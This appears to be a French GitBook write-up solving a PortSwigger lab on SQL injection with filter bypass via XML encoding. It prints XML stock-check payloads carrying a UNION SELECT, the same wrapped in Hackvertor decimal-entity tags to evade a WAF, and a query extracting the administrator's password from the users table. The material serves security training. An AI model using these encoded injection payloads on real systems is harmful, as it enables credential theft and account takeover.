---
icon: database
---

# Contournement des filtres avec codage XML dans les injections SQL

### SQL injection with filter bypass via XML encoding

{% embed url="https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding" %}

Ce laboratoire contient une vulnérabilité d’injection SQL dans la fonctionnalité de vérification de stock. Les résultats de la requête sont renvoyés dans la réponse de l’application ; on peut donc utiliser une attaque `UNION` pour récupérer des données depuis d’autres tables.\
La base de données contient une table `users` qui contient les noms d’utilisateur et les mots de passe des utilisateurs enregistrés. Pour résoudre le laboratoire, effectuez une attaque d’injection SQL pour récupérer les identifiants de l’utilisateur admin, puis connectez-vous à son compte.

Exemples fournis :

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>2</productId>
  <storeId>2 union select 1</storeId>
</stockCheck>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{32FB8608-C2D3-4A07-9E99-943CEF22E474}.png" alt=""><figcaption></figcaption></figure>

* Extension Hackvertor — entités décimales

<figure><img src="../../.gitbook/assets/{41215D91-8A2E-4FFF-894D-C1C511F408A8}.png" alt=""><figcaption></figcaption></figure>

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>2</productId>
  <storeId><@dec_entities>2 union select 1</@dec_entities></storeId>
</stockCheck>

<@dec_entities>
2 union select password from users where username='administrator'
</@dec_entities>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{27FBB3CC-A538-422C-B9F9-475B42F32210}.png" alt=""><figcaption></figcaption></figure>
